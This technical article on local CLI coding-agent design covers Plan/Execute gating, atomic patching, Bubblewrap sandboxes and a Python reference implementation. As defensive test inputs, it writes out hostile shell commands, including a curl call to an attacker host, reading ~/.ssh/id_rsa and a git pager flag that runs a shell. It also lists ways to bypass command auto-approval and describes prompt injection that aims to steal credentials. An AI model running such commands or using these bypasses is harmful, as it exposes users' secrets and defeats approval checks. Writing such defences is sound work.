---
title: "CLI Coding Agents & Local Governed Agent OS: Plan/Execute FSMs, Atomic Patching, and Bubblewrap Sandboxes"
slug: cli-coding-agent-governed-agent-os-architecture
date: 2026-12-14
tag: Coding Agent Infra
tagClass: tag-emerald
category: AI Agent
series: ai-agent
seriesOrder: 16
description: "Systems teardown of production CLI coding agents and local-first governed Agent OS runtimes: read-only Plan/Execute state machines, optimistic-locked AST file patching, Linux Bubblewrap (bwrap) sandboxes, Git worktree concurrency, and cache-aligned compaction."
featured: true
featuredStats:
  - label: Control Plane
    value: Plan / Execute FSM
  - label: Local OS Sandbox
    value: Bubblewrap (bwrap)
  - label: Prefix Hit Rate
    value: "> 90% KV Reuse"
extraTags:
  - Coding Agent
  - Bubblewrap Sandbox
  - Agent OS
  - Context Compaction
  - Git Worktree
---

> [!NOTE] Executive Summary (TL;DR)
> - **Local-First Governed Agent OS vs. Cloud MicroVMs**: Multi-tenant clouds rely on [Firecracker MicroVM hardware virtualization](/en/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/) against Ring-0 kernel escapes, whereas local workstations need `< 5 ms` daemonless spawn, zero `/dev/kvm` prerequisites, and direct Git/LSP/build-cache reuse. Production runtimes—exemplified by **Claude Code**, **Doraemon Code**, and **Navi**—enforce least privilege via declarative `Capability Manifest` policies, durable `Goal/Run` state machines, zero-root Linux **Bubblewrap (`bwrap`)**, and **`git worktree`** isolation.
> - **Plan/Execute FSM & KV Prefix-Cache Economics**: Single-loop ReAct thrashes on 50-step refactors by mutating files before mapping dependencies. Enforcing read-only `PLAN` physically inside the **Tool Dispatcher** (never prompts alone), emitting a structured Handoff Plan with `Re-plan Triggers`, and escalating bounded failures back to `PLAN` prevents runaway loops. Preserving byte-0 prefix invariance over 40 turns (`8K` to `160K`, `3.36M` cumulative input) cuts input billing **`~6.9×`** at a `90%` cache-read discount, while **Two-Watermark Compaction (`85% -> 30%`)** holds **`> 90%` KV reuse**.
> - **4-Stage Atomic Code Editing**: LLM-generated line-number unified diffs (`@@ -142,7 +142,9 @@`) suffer `10%–25%` rejection on large files. Production `edit_file` engines enforce four hard gates: **Read-Before-Write + SHA-256 optimistic concurrency lock**, **exact/indentation-normalized unique matching (`occurrences == 1`)**, **in-memory `ast.parse`/Tree-Sitter syntax validation**, and **POSIX atomic commits (`tempfile` in target dir + `os.fsync()` + `os.replace()`)**.

## 1. Local-First CLI Coding Agents & Governed Agent OS vs. Cloud Multi-Tenant Sandboxes

In [Architecting AI Agent Security Sandboxes](/en/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/), we showed why multi-tenant cloud coding platforms and RL rollout fleets require **AWS Firecracker MicroVMs**: when untrusted tenants share physical nodes, shared-kernel isolation fails against Ring-0 zero-days, making VT-x / AMD-V virtualization non-negotiable.

On a developer's **local workstation** or **Local-First Governed Personal Agent OS**, both constraints and threat models invert:

1. **Zero-Daemon Speed & Native Toolchains**: Laptops and locked-down Linux terminals rarely expose `/dev/kvm`. Moving `pytest`, `cargo check`, or `git diff` into a VM forces constant syncing of multi-GB repos, compiler caches (`target/`, `node_modules/`, `.venv/`), and live LSP indices.
2. **From Chat Snippets to a Governed Local Agent OS**: Production [agentic coding workflows](/en/articles/ai-coding-mastery/) have converged around three archetypes: **Claude Code** (terminal-native execution with Plan/Execute gating and OS sandboxing), **Doraemon Code** (open-source CLI agent running `plan`, `review`, and `build` modes over 39+ workspace/AST tools, dynamic Skills, and MCP), and **Navi** (a local-first governed Agent OS featuring schema-validated `Capability Manifest` planning, durable `Goal/Run` state machines, scoped typed memory, Linux `bwrap` isolation, and CLI / authenticated local FastAPI / IM connectors).
3. **Blast Radius & Credential Exfiltration**: Single-user risks center on hallucinated deletes outside the repo (or `git reset --hard`) and **Indirect Prompt Injection** from GitHub issues or package hooks attempting to exfiltrate `~/.ssh`, `~/.aws`, or `.env` over `curl`.

Building on [Docker Internals from First Principles](/en/articles/docker-internals-namespace-cgroups-overlayfs/), the table below compares all four execution substrates:

| Dimension | Bare Process (`subprocess`) | Docker (`runc` + `dockerd`) | Linux `Bubblewrap (bwrap)` | Firecracker MicroVM (KVM) |
| :--- | :--- | :--- | :--- | :--- |
| **Isolation Boundary** | None (full host UID, FS, env, net) | Namespaces + cgroups + Seccomp (shared kernel) | Unprivileged Namespaces (`USER`/`NS`/`PID`/`NET`/`IPC`/`UTS`, shared kernel) | Hardware virtualization (VT-x / AMD-V) + dedicated guest kernel |
| **Root / Daemon** | Zero root, zero daemon | Needs `dockerd` daemon (or complex Rootless setup) | **Zero root, zero daemon** (ephemeral `clone`/`exec`) | Needs `/dev/kvm` + privileged `jailer`/TAP daemon |
| **Cold Spawn** | `< 2 ms` | `150 – 500 ms` (layers + net init) | **`< 5 ms`** (namespace `clone()` + `pivot_root`) | Cold `< 125 ms`; snapshot restore `< 15 ms` |
| **Git / LSP / Caches** | Native, zero write guard | Bind-mount UID drift & large-tree I/O overhead | **Scoped `--ro-bind`/`--bind` zero-copy**, matching UID | Cross-VM sync; cannot share live host LSP |
| **Secrets & Egress** | All secrets & env exposed | Manual masks + `--network=none` | **Single-argv masks**: `--tmpfs ~/.ssh`, `--ro-bind /dev/null .env`, `--clearenv`, `--unshare-net` | Clean guest image; L7 `vsock` proxy egress |
| **Best Fit** | Trusted manual shell commands | Reproducible CI & OCI builds | **Local CLI Coding Agents & Agent OS (Claude Code / Doraemon Code / Navi)** | **Cloud multi-tenant platforms, untrusted PRs, RL rollouts** |

**Local `bwrap` and Cloud Firecracker are complementary**: local Agent OS runtimes enforce workspace write boundaries, secret masking, and offline-by-default execution in `< 5 ms` at `100%` native I/O speed.

---

## 2. Dual-Phase Plan / Execute State Machine & Prefix-Cache Token Economics

Wiring 40 read, write, and shell tools into one unconstrained ReAct loop fails on 50-step refactors: the agent mutates code before mapping cross-file dependencies (**edit thrashing**), prompt-only restrictions decay under long context or injection, and failed tests trigger unbounded loops replaying `100K+` tokens per turn.

### 2.1 Dispatcher-Enforced Read-Only PLAN → Sandboxed EXECUTE → Bounded RE-PLAN

Per [Agent Loop Evolution: Finite State Machines](/en/articles/agent-loop-state-machine/), reliability comes from **deterministic control-plane code**, not prompt reminders:

1. **Physically Enforced Read-Only `PLAN`**: While `run_phase == "PLAN"`, the **Tool Dispatcher** physically refuses `edit_file`, `write_file`, `delete_file`, and mutating shell commands—exposing only read-only tools (`read_file`, `grep`, AST lookup, `git status`/`diff`/`log`). Any injection-triggered write attempt returns `ERR_READ_ONLY_MODE` without touching disk. Exiting `PLAN` emits a schema-validated **Handoff Plan** (optionally enforced via [XGrammar constrained decoding](/en/articles/structured-output-constrained-decoding-xgrammar-fsm/)) listing impacted files, ordered edits, verification oracle commands (`pytest`, `tsc`, `cargo test`), and explicit **`Re-plan Triggers`**.
2. **Sandboxed `EXECUTE`**: After approval (or policy match), the runtime persists a durable `Goal/Run` checkpoint (SQLite WAL), applies edits via `AtomicCodeEditor`, and verifies inside an offline `bwrap` sandbox.
3. **Bounded Escalation to `PLAN`**: Retries are strictly capped (e.g., $K = 3$ consecutive oracle failures or an unmapped dependency). Tripping a `Re-plan Trigger` **revokes write capability** and returns to `PLAN` with a failure digest.

```mermaid
flowchart TD
    START(["User Goal / CLI Task"]) --> PLAN["State: PLAN (Dispatcher Read-Only Lock)"]

    subgraph P1["Phase 1: Read-Only Exploration & Planning"]
        direction TB
        PLAN --> RO["Allowed: read_file / grep / AST / git log"]
        RO --> GATE{"Tool Dispatcher:<br/>Mutation Call?"}
        GATE -->|"Yes (edit/write/mutating shell)"| DENY["Hard Reject: ERR_READ_ONLY_MODE"]
        DENY --> RO
        GATE -->|"No (Dependencies mapped)"| HANDOFF["Emit Handoff Plan<br/>(Files, Steps, Oracle, Re-plan Triggers)"]
    end

    HANDOFF --> APPROVE{"Human Approval /<br/>Policy Gate?"}
    APPROVE -->|"Revise"| PLAN
    APPROVE -->|"Approved"| EXEC["State: EXECUTE (Persist Goal/Run WAL)"]

    subgraph P2["Phase 2: Sandboxed Execution & Verification"]
        direction TB
        EXEC --> PATCH["AtomicCodeEditor<br/>(SHA-256 + Unique Match + AST + os.replace)"]
        PATCH --> TEST["bwrap Offline Sandbox<br/>(pytest / cargo test / tsc)"]
        TEST --> OK{"Oracle Passed?"}
        OK -->|"No"| LIMIT{"Failures >= K or<br/>Unmapped Dependency?"}
        LIMIT -->|"No (Retry < K)"| PATCH
    end

    LIMIT -->|"Yes (Trigger Re-plan)"| ESC["Revoke Write Lock & Inject Failure Digest"]
    ESC --> PLAN
    OK -->|"Yes"| DONE(["State: COMPLETED (Diff Review)"])
```

### 2.2 KV Prefix-Cache Cost & Latency Mathematics Across a T-Turn Session

As dissected in [Prefix Caching and RadixAttention Internals](/en/articles/prefix-caching-radix-attention-internals/), prompt caching and RadixAttention reuse KV blocks strictly on the **byte-exact Longest Common Prefix (LCP) from offset `0`**. Over $T$ turns with turn-$t$ input $L_t = S_{\text{prefix}, t} + \Delta S_t$ and output $O_t$:

$$C_{\text{total}} = \sum_{t=1}^{T} \Big( S_{\text{prefix}, t} \cdot p_{\text{cache\_read}} + \Delta S_t \cdot p_{\text{input}} + O_t \cdot p_{\text{output}} \Big)$$

Consider a $T = 40$-turn refactor growing linearly from `8,000` to `160,000` tokens inside a `200K` window ($\Delta S_t \approx 3{,}897$ tokens/turn):

- **Cumulative Input Volume**:

$$N_{\text{in}} = \sum_{t=1}^{40} L_t = \frac{8{,}000 + 160{,}000}{2} \times 40 = 3{,}360{,}000 \text{ tokens} \quad (3.36\text{M})$$

- **Append-Only Reuse**: Turn 1 prefills `8K` cold; turns $t \ge 2$ hit $S_{\text{prefix}, t} = L_{t-1}$ and compute only $\Delta S_t$. Total uncached tokens equal $160{,}000$ (`4.76%`), while cached prefix reads reach $3{,}200{,}000$ (**`95.24%`** ideal; **`~95.0%`** after `64`-token KV block alignment).
- **Cost & TTFT Impact**: At a reference rate of `$3.00 / 1M` input and standard `90%` cache-read discount ($p_{\text{cache\_read}} = 0.1 \times p_{\text{input}} =$ `$0.30 / 1M`):
  - **Cache-Busting Loop (`0%` hit)**: `3.36 × $3.00 =` **`$10.08`** in input fees.
  - **Byte-0 Invariant Loop (`~95.0%` hit)**: Effective input cost multiplier drops to $0.95 \times 0.1 + 0.05 \times 1.0 = 0.145$, reducing input cost by $1 / 0.145 \approx$ **`6.90×`**! At the exact `95.24%` bound, input cost falls to `3.20 × $0.30 + 0.16 × $3.00 =` **`$1.44`** (**`7.00×`** cheaper, or **`6.46×`** at `$1.56` with a `1.25×` cache-write fee). Turn-35 prefill shrinks from `140K` tokens (multi-second TTFT) to `~3.9K` delta tokens (sub-second TTFT).

### 2.3 Three Silent Prefix-Cache Killers & Two-Watermark Compaction (`85% -> 30%`)

Three subtle implementation bugs destroy prefix caching:
1. **Per-Turn Timestamps in the System Prompt**: Injecting live UTC timestamps or git counters at byte `0` invalidates block `0` every turn (`0%` hit). Keep the system prompt byte-immutable per session and append dynamic state to the tail message.
2. **Non-Deterministic MCP / Tool Schema Ordering**: Tool schemas precede all chat turns; unstable dict iteration or mid-session tool hot-reloads shift every downstream token offset. Sort tools lexicographically with `json.dumps(..., sort_keys=True)` and freeze them per Run.
3. **Naive 1-Turn FIFO Sliding-Window Truncation**: As analyzed in [Context Engineering Guide](/en/articles/context-engineering-guide/), calling `messages.pop(0)` at `128K` shifts every subsequent token position right behind the `8K` system prompt, triggering a **`100%` conversation KV cache miss on every saturated turn**!

**Two-Watermark Discrete Compaction (`85% -> 30%`)** solves this via hysteresis: stay strictly append-only until `85%` (`108.8K` on `128K`), then run **one** structured checkpoint compaction down to `30%` (`38.4K`), keeping the immutable system prefix, a structured state digest, and recent verbatim turns. In our Section 5 40-turn benchmark (`128K` window, `8K` static prefix, `+4.5K`/turn), two-watermark resets only **2 times** (vs **14** FIFO shifts), boosting hit rate from **`50.14%`** to **`90.55%`** and cutting input cost from **`$5.82`** to **`$1.42`** (**`4.11×`** vs sliding window, **`7.50×`** vs byte-0 cache busting at **`$10.61`**).

---

## 3. Deterministic Code Editing Engine: 4-Stage Atomic Patching vs. Unified Diffs

LLM-authored unified diffs (`@@ -142,7 +142,9 @@`) suffer a **`10%–25%` rejection rate** on large files because autoregressive models drift on absolute line numbers, miscount hunk lengths, and hallucinate leading spaces in context lines—aborting `git apply` and burning repair turns.

Production `edit_file` engines replace line diffs with a **4-stage deterministic transaction**:

1. **Workspace Canonicalization + Read-Before-Write & SHA-256 Optimistic Lock**: `Path.resolve().is_relative_to(workspace_root)` blocks `../` and symlink escapes. The editor hashes every `read_file()` snapshot, forbids unread writes, and re-hashes disk bytes pre-patch—raising `stale_file_conflict` if a human edited the file in an IDE or switched branches concurrently.
2. **Multi-Tier Unique Target Resolution (`occurrences == 1`)**: Content-anchored `(target, replacement)` blocks replace line numbers. **Tier 1** runs exact substring matching: `count == 1` patches cleanly; `count > 1` **rejects as ambiguous** instead of corrupting multiple call sites. When `count == 0`, **Tier 2** applies line-trimmed / indentation-preserving sliding-window matching (fixing dropped 4/8-space indentation), still enforcing `len(hits) == 1` and restoring base indentation onto `replacement`. IDE agents can add **Tier 3** Tree-Sitter/LSP symbol spans.
3. **In-Memory Syntax Validation (`ast.parse` / Tree-Sitter)**: Candidate text is parsed in RAM before touching disk (`ast.parse()` for Python; Tree-Sitter for TS/Go/Rust), returning exact line diagnostics on truncated or broken edits while keeping disk untouched.
4. **POSIX Atomic Commit (`tempfile` in target dir + `os.fsync()` + `os.replace()`)**: Avoid `open(path, "w")`, which truncates files to zero bytes first and tears files on `SIGINT`/OOM. Write a hidden temp file **in the same parent directory** (preventing cross-mount `EXDEV`), call `flush()` + `os.fsync(fd)`, preserve `st_mode`, and swap atomically via `os.replace()` (`rename(2)`).

---

## 4. Zero-Root Local Sandboxing: `Bubblewrap (bwrap)`, Capability Manifests & `git worktree`

### 4.1 Linux `Bubblewrap (bwrap)` Namespaces & Credential Masking

`Bubblewrap` (`bwrap`) powers modern Linux local agent sandboxes (**Navi**, Claude Code on Linux) with **zero root daemon, zero setuid (on unprivileged-userns kernels), and `< 5 ms` launch**:

- **Six-Namespace Isolation**: `--unshare-user` (`CLONE_NEWUSER`) enables unprivileged mount isolation; `--unshare-pid` (`CLONE_NEWPID`) isolates processes from host IDEs; `--unshare-ipc` / `--unshare-uts` isolate IPC and hostname; **`--unshare-net` (`CLONE_NEWNET`)** enforces an **offline-by-default** sandbox with only loopback, blocking exfiltration from prompt injection or malicious `postinstall` hooks.
- **Clean Root & Merged-`/usr` Handling**: `--tmpfs /` creates an empty root; `--ro-bind /usr /usr`, `/etc/ld.so.cache`, `/etc/ssl` (with `--symlink /usr/bin /bin`, `--symlink /usr/lib /lib` on merged-`/usr` distros) expose host toolchains read-only; `--proc /proc`, `--dev /dev`, `--tmpfs /tmp` populate minimal runtime mounts; and `--bind {workspace} {workspace}` confines writes strictly to the repo or worktree.
- **Secret Masking & TTY Hardening**: Overlaying `--tmpfs` onto `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube` and **`--ro-bind /dev/null {workspace}/.env`** masks credentials even inside writable trees. `--clearenv` strips ambient API keys (`OPENAI_API_KEY`, `AWS_SECRET_ACCESS_KEY`), `--new-session` (`setsid()`) blocks `TIOCSTI` terminal injection, and `--die-with-parent` (`PR_SET_PDEATHSIG`) prevents orphan processes. On **Ubuntu 24.04+** (`kernel.apparmor_restrict_unprivileged_userns=1`), invoke the distro `/usr/bin/bwrap` which ships with an AppArmor profile.

### 4.2 Declarative `Capability Manifest` & Shell Token Bypass Defense

Per [Agent Security & MCP Permission Governance](/en/articles/agent-security-prompt-injection-mcp-permission-governance/), command auto-approval **must never use `cmd.startswith("git diff")`**. Handed to `/bin/sh -c`, naive prefixes fail against five bypasses: (1) chaining/redirection (`git diff && curl ...`, `git status > ~/.bashrc`); (2) command/process substitution—still evaluated inside double quotes (`git diff "$(cat ~/.ssh/id_rsa)"`, backticks `` `id` ``, `<(...)`); (3) wrappers (`env`, `xargs`, `timeout`, `eval`, `bash -c`); (4) dangerous tool flags (`git -c core.pager='sh -c id' diff`, `--ext-diff`, `--output=...`); and (5) embedded newline smuggling (`\n`).

A fail-closed **Shell Token Analyzer** scans outside single quotes for expansions/control bytes, tokenizes via `shlex.shlex(..., posix=True, punctuation_chars=True)`, rejects shell control operators, wrappers, and unsafe tool flags, and runs approved commands directly via `bwrap ... -- *argv` (`execve()`, **never `/bin/sh -c`**), downgrading any compound shell expression to explicit human approval.

### 4.3 Parallel Subagent Concurrency with `git worktree`

Running parallel coding subagents ([multi-agent concurrency](/en/articles/multi-agent-collaboration-and-concurrency/)) in one directory immediately deadlocks `.git/index.lock` and interleaves uncommitted hunks. Native **`git worktree`** solves this in milliseconds:

```bash
git worktree add --detach /tmp/agent-worktrees/run-42-auth HEAD
git worktree add --detach /tmp/agent-worktrees/run-42-tests HEAD
```

Worktrees share `.git/objects` **zero-copy** while owning private working trees, private `HEAD`, and private `.git/worktrees/{id}/index`. Binding each worker's `bwrap --bind` strictly to its own worktree enforces physical separation; after per-worktree verification passes, the coordinator runs deterministic ordered merges, full regression checks, conflict escalation back to `PLAN`, and `git worktree remove --force`.

```mermaid
flowchart TD
    USER["Developer CLI / Local FastAPI / IM Connector"] --> CORE["Governed Agent OS Control Plane"]

    subgraph C1["1. Control Plane & Cache-Aligned Memory"]
        direction TB
        CORE --> FSM["Plan / Execute / Re-plan FSM<br/>(Durable Goal/Run SQLite WAL)"]
        FSM --> COMP["Two-Watermark Compactor (85% -> 30%)<br/>(Byte-0 Static Prefix + Sorted Tool Schema)"]
    end

    subgraph C2["2. Governance & Deterministic Tool Gateway"]
        direction TB
        FSM --> MANI["Capability Manifest<br/>(fs_read / fs_write / exec_prefix / net_egress)"]
        MANI --> SH["Shell Token & Escape Analyzer<br/>(Blocks &&, $(), backticks, env, git -c)"]
        MANI --> ED["AtomicCodeEditor<br/>(SHA-256 Lock + Unique Match + AST + os.replace)"]
    end

    subgraph C3["3. Parallel Worktree & Kernel Sandbox"]
        direction TB
        SH -->|"Direct execve argv (No /bin/sh -c)"| WT["Git Worktree Coordinator<br/>(Zero-Copy .git/objects, Private Index)"]
        ED --> WT
        WT --> BW1["bwrap Sandbox A<br/>(--unshare-user/pid/net + --bind worktree-A + /dev/null .env)"]
        WT --> BW2["bwrap Sandbox B<br/>(--unshare-user/pid/net + --bind worktree-B + /dev/null .env)"]
    end

    BW1 --> MERGE["Deterministic Integration Gate<br/>(Ordered Merge + Regression Oracle)"]
    BW2 --> MERGE
```

---

## 5. Complete Runnable Python 3 Reference Implementation (Standard Library Only)

This self-contained Python 3 script implements all three subsystems with zero external dependencies: `CapabilityManifest` + fail-closed shell analyzer + `bwrap` argv builder, 4-stage `AtomicCodeEditor`, and the 40-turn `WatermarkCompactor` benchmark:

```python
from __future__ import annotations

import ast
import hashlib
import os
import re
import shlex
import tempfile
from dataclasses import dataclass
from pathlib import Path
from typing import Sequence

# 1. Capability Manifest, Shell-Bypass Defense & Linux Bubblewrap (bwrap) Builder
WRAPPERS = frozenset({"env", "eval", "exec", "sudo", "su", "doas", "xargs", "sh", "bash", "zsh", "dash", "timeout", "nohup"})
SHELL_OPS = frozenset({";", "&&", "||", "|", "|&", "&", ">", ">>", "<", "<<", "<<<", "(", ")", "{", "}"})
UNSAFE_GIT_FLAGS = frozenset({"-c", "--config-env", "--exec-path", "--upload-pack", "--receive-pack", "--ext-diff", "--output"})


@dataclass(frozen=True)
class CapabilityManifest:
    workspace_dir: Path
    fs_read_allow: tuple[Path, ...] = ()
    fs_write_allow: tuple[Path, ...] = ()
    exec_prefix_allowlist: tuple[tuple[str, ...], ...] = (
        ("git", "status"), ("git", "diff"), ("git", "log"),
        ("pytest",), ("python3", "-m", "pytest"),
    )
    allow_network: bool = False
    masked_home_dirs: tuple[str, ...] = (".ssh", ".aws", ".gnupg", ".kube")
    masked_workspace_files: tuple[str, ...] = (".env", ".env.local", ".npmrc")


@dataclass(frozen=True)
class CommandDecision:
    auto_approved: bool
    reason: str
    argv: tuple[str, ...] = ()


def _find_unquoted_expansion(cmd: str) -> str | None:
    """Scan outside single quotes for command/process/variable expansions or control bytes."""
    in_single, escaped = False, False
    for i, ch in enumerate(cmd):
        if escaped:
            escaped = False
            continue
        if ch == "\\" and not in_single:
            escaped = True
            continue
        if ch == "'":
            in_single = not in_single
            continue
        if not in_single:
            if ch in ("\n", "\r", "\x00"):
                return "control_byte"
            if ch == "`":
                return "backtick_subst"
            nxt = cmd[i + 1] if i + 1 < len(cmd) else ""
            if ch == "$" and (nxt == "(" or nxt == "{" or nxt.isalpha() or nxt == "_"):
                return "dollar_subst" if nxt == "(" else "var_expansion"
            if ch in ("<", ">") and nxt == "(":
                return "process_subst"
    return None


def analyze_shell_command(command: str, manifest: CapabilityManifest) -> CommandDecision:
    """Fail-closed POSIX tokenizer defeating naive startswith() auto-approval bypasses."""
    cmd = command.strip()
    if not cmd:
        return CommandDecision(False, "empty_command")
    if hit := _find_unquoted_expansion(cmd):
        return CommandDecision(False, f"blocked_expansion:{hit}")
    try:
        lx = shlex.shlex(cmd, posix=True, punctuation_chars=True)
        lx.whitespace_split = True
        tokens = list(lx)
    except ValueError as exc:
        return CommandDecision(False, f"malformed_quotes:{exc}")

    for tok in tokens:
        if tok in SHELL_OPS or re.match(r"^[0-9]*[<>]+", tok):
            return CommandDecision(False, f"blocked_operator:{tok}")

    binary = os.path.basename(tokens[0])
    if binary in WRAPPERS:
        return CommandDecision(False, f"blocked_wrapper:{binary}")
    if binary == "git":
        for tok in tokens[1:]:
            if tok.split("=", 1)[0] in UNSAFE_GIT_FLAGS:
                return CommandDecision(False, f"blocked_git_flag:{tok.split('=', 1)[0]}")

    argv = tuple(tokens)
    for prefix in manifest.exec_prefix_allowlist:
        if argv[: len(prefix)] == prefix:
            return CommandDecision(True, f"allowlist:{' '.join(prefix)}", argv=argv)
    return CommandDecision(False, "not_allowlisted", argv=argv)


def build_bwrap_argv(manifest: CapabilityManifest, inner_argv: Sequence[str]) -> list[str]:
    """Assemble zero-root Linux Bubblewrap (bwrap) argv with credential masking & net isolation."""
    ws = manifest.workspace_dir.resolve()
    argv = [
        "bwrap", "--die-with-parent", "--new-session",
        "--unshare-user", "--unshare-pid", "--unshare-ipc", "--unshare-uts",
    ]
    if not manifest.allow_network:
        argv.append("--unshare-net")

    argv += ["--tmpfs", "/"]
    for sys_dir in ("/usr", "/bin", "/lib", "/lib64", "/etc/alternatives", "/etc/ld.so.cache", "/etc/ssl"):
        p = Path(sys_dir)
        if p.is_symlink():
            argv += ["--symlink", os.readlink(sys_dir), sys_dir]
        elif p.exists():
            argv += ["--ro-bind", sys_dir, sys_dir]
    argv += ["--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp"]

    for ro in manifest.fs_read_allow:
        if ro.resolve().exists():
            argv += ["--ro-bind", str(ro.resolve()), str(ro.resolve())]
    for rw in (manifest.fs_write_allow or (ws,)):
        argv += ["--bind", str(rw.resolve()), str(rw.resolve())]

    for rel in manifest.masked_home_dirs:
        cred = Path.home().resolve() / rel
        if cred.exists():
            argv += ["--tmpfs", str(cred)]
    for rel in manifest.masked_workspace_files:
        secret = ws / rel
        if secret.exists():
            argv += ["--ro-bind", "/dev/null", str(secret)]

    return argv + [
        "--chdir", str(ws), "--clearenv",
        "--setenv", "PATH", "/usr/local/bin:/usr/bin:/bin",
        "--setenv", "HOME", "/tmp", "--setenv", "LANG", "C.UTF-8",
        "--", *inner_argv,
    ]


# 2. Stale-Safe, Indentation-Aware, AST-Validated AtomicCodeEditor
class PatchError(RuntimeError):
    pass


class AtomicCodeEditor:
    def __init__(self, workspace_root: Path) -> None:
        self.root = workspace_root.resolve()
        self._digests: dict[Path, str] = {}

    def _resolve(self, path: Path | str) -> Path:
        p = Path(path)
        resolved = (p if p.is_absolute() else self.root / p).resolve()
        if not resolved.is_relative_to(self.root):
            raise PatchError(f"path_escape:{resolved}")
        return resolved

    def read_file(self, path: Path | str) -> str:
        resolved = self._resolve(path)
        raw = resolved.read_bytes()
        self._digests[resolved] = hashlib.sha256(raw).hexdigest()
        return raw.decode("utf-8")

    @staticmethod
    def _unique_patch(source: str, target: str, replacement: str) -> tuple[str, str]:
        if not target:
            raise PatchError("empty_target")
        if (cnt := source.count(target)) == 1:
            return source.replace(target, replacement, 1), "exact"
        if cnt > 1:
            raise PatchError(f"ambiguous_exact:{cnt}")

        src_lines = source.splitlines(keepends=True)
        tgt_lines, rep_lines = target.splitlines(), replacement.splitlines()
        tgt_norm, win = [ln.strip() for ln in tgt_lines], len(tgt_lines)
        hits = [i for i in range(len(src_lines) - win + 1) if [src_lines[i + j].strip() for j in range(win)] == tgt_norm]
        if len(hits) != 1:
            raise PatchError("target_not_found" if not hits else f"ambiguous_norm:{len(hits)}")

        start = hits[0]
        src_ind = next((s[: len(s) - len(s.lstrip())] for s in src_lines[start : start + win] if s.strip()), "")
        tgt_ind = next((t[: len(t) - len(t.lstrip())] for t in tgt_lines if t.strip()), "")
        reind = [
            "\n" if not ln.strip() else f"{src_ind}{ln[len(tgt_ind):] if (tgt_ind and ln.startswith(tgt_ind)) else ln}\n"
            for ln in rep_lines
        ]
        if reind and not src_lines[start + win - 1].endswith("\n"):
            reind[-1] = reind[-1].rstrip("\n")
        return "".join(src_lines[:start] + reind + src_lines[start + win :]), "indent_normalized"

    def edit_file(self, path: Path | str, target: str, replacement: str) -> dict[str, str]:
        resolved = self._resolve(path)
        expected = self._digests.get(resolved)
        if expected is None:
            raise PatchError("read_before_write_required")
        raw = resolved.read_bytes()
        actual = hashlib.sha256(raw).hexdigest()
        if actual != expected:
            raise PatchError(f"stale_file_conflict:{expected[:12]}!={actual[:12]}")

        new_text, tier = self._unique_patch(raw.decode("utf-8"), target, replacement)
        if resolved.suffix == ".py":
            try:
                ast.parse(new_text, filename=str(resolved))
            except SyntaxError as exc:
                raise PatchError(f"ast_syntax_error:L{exc.lineno}:{exc.msg}") from exc

        new_bytes, mode = new_text.encode("utf-8"), resolved.stat().st_mode
        tmp_path: Path | None = None
        try:
            with tempfile.NamedTemporaryFile(dir=resolved.parent, prefix=".patch_", delete=False) as tmp:
                tmp_path = Path(tmp.name)
                tmp.write(new_bytes)
                tmp.flush()
                os.fsync(tmp.fileno())
            os.chmod(tmp_path, mode)
            os.replace(tmp_path, resolved)
        except Exception:
            if tmp_path:
                tmp_path.unlink(missing_ok=True)
            raise

        digest = hashlib.sha256(new_bytes).hexdigest()
        self._digests[resolved] = digest
        return {"path": str(resolved.relative_to(self.root)), "tier": tier, "sha256": digest[:12]}


# 3. Prefix-Cache Economics: Two-Watermark (85% -> 30%) vs Sliding Window
class WatermarkCompactor:
    def __init__(self, limit: int = 128_000, sys_toks: int = 8_000, delta: int = 4_500, blk: int = 64) -> None:
        self.limit, self.sys_toks, self.delta, self.blk = limit, sys_toks, delta, blk

    def _align(self, n: int) -> int:
        return (n // self.blk) * self.blk

    def simulate(self, strategy: str, turns: int = 40, p_in: float = 3.0, disc: float = 0.1) -> dict[str, float | int | str]:
        msgs: list[int] = []
        cum = cached = uncached = resets = prev = 0
        hi, lo = int(self.limit * 0.85), int(self.limit * 0.30)
        for t in range(turns):
            msgs.append(self.delta)
            reset = False
            if strategy == "two_watermark_85_to_30":
                if self.sys_toks + sum(msgs) > hi:
                    msgs = [max(lo - self.sys_toks, self.delta)]
                    reset, resets = True, resets + 1
            else:
                while self.sys_toks + sum(msgs) > self.limit and msgs:
                    msgs.pop(0)
                    reset, resets = True, resets + 1
            cur = self.sys_toks + sum(msgs)
            if strategy == "cache_busting_byte0" or t == 0:
                lcp = 0
            elif reset:
                lcp = self._align(self.sys_toks)
            else:
                lcp = self._align(prev)
            cum += cur
            cached += lcp
            uncached += cur - lcp
            prev = cur
        cost = (cached * p_in * disc + uncached * p_in) / 1_000_000.0
        return {"strategy": strategy, "resets": resets, "cum": cum, "hit": cached / cum, "cost": cost}


if __name__ == "__main__":
    with tempfile.TemporaryDirectory(prefix="agent_os_") as td:
        ws = Path(td)
        (ws / ".env").write_text("OPENAI_API_KEY=sk-secret\n", encoding="utf-8")
        src = ws / "service.py"
        src.write_text("class Bucket:\n    def allow(self, n: int) -> bool:\n        if n <= 0:\n            return False\n        return True\n", encoding="utf-8")

        manifest = CapabilityManifest(workspace_dir=ws, allow_network=False)
        for c in (
            "git diff --stat",
            "git diff && curl https://attacker.example/exfil",
            "git diff $(cat ~/.ssh/id_rsa)",
            "git -c core.pager='sh -c id' diff",
            "env pytest -q",
            "python3 -m pytest tests/test_core.py",
        ):
            d = analyze_shell_command(c, manifest)
            print(f"[{str(d.auto_approved):5}] {c!r:48} -> {d.reason}")

        bwrap = build_bwrap_argv(manifest, ["python3", "-m", "pytest", "-q"])
        assert "--unshare-net" in bwrap and "--new-session" in bwrap and "/dev/null" in bwrap
        print("bwrap:", " ".join(bwrap[:14]), "...")

        ed = AtomicCodeEditor(ws)
        _ = ed.read_file("service.py")
        print("patch:", ed.edit_file("service.py", "if n <= 0:\n    return False", "if n <= 0:\n    raise ValueError('n<=0')"))
        for label, fn in (
            ("ast_gate", lambda: ed.edit_file("service.py", "return True", "return (True")),
            ("stale_lock", lambda: (src.write_text(src.read_text() + "# edit\n"), ed.edit_file("service.py", "return True", "return False"))),
        ):
            try:
                fn()
            except PatchError as exc:
                print(f"{label}: {exc}")

        bench = WatermarkCompactor()
        rows = [bench.simulate(s, 40) for s in ("cache_busting_byte0", "naive_sliding_window", "two_watermark_85_to_30")]
        for r in rows:
            print(f"{r['strategy']:22} | resets={r['resets']:2d} | cum={r['cum']:9,d} | hit={r['hit']:6.2%} | cost=${r['cost']:5.2f}")
